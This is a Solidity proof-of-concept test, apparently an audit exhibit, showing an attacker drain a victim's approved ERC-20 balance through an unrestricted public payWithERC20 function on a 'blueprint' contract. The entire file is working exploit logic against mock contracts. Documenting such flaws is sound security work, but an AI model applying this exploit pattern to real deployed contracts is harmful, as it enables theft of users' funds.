// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_9002_L04_r2 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address victim = address(0xB0B);
        address attacker = address(0xA77AC4);
        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));

        // Admin registers the payment token and sets a normal creation cost.
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);

        // Victim funds wallet and approves the protocol for normal agent creation.
        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), 1000e18);

        // Attacker abuses the unrestricted public payWithERC20 to drain the
        // victim's approved balance to themselves.
        uint256 beforeBal = mockToken.balanceOf(attacker);
        vm.prank(attacker);
        blueprint.payWithERC20(address(mockToken), 500e18, victim, attacker);
        uint256 afterBal = mockToken.balanceOf(attacker);

        assertGt(afterBal, beforeBal, "attacker did not drain victim tokens");
    }
}
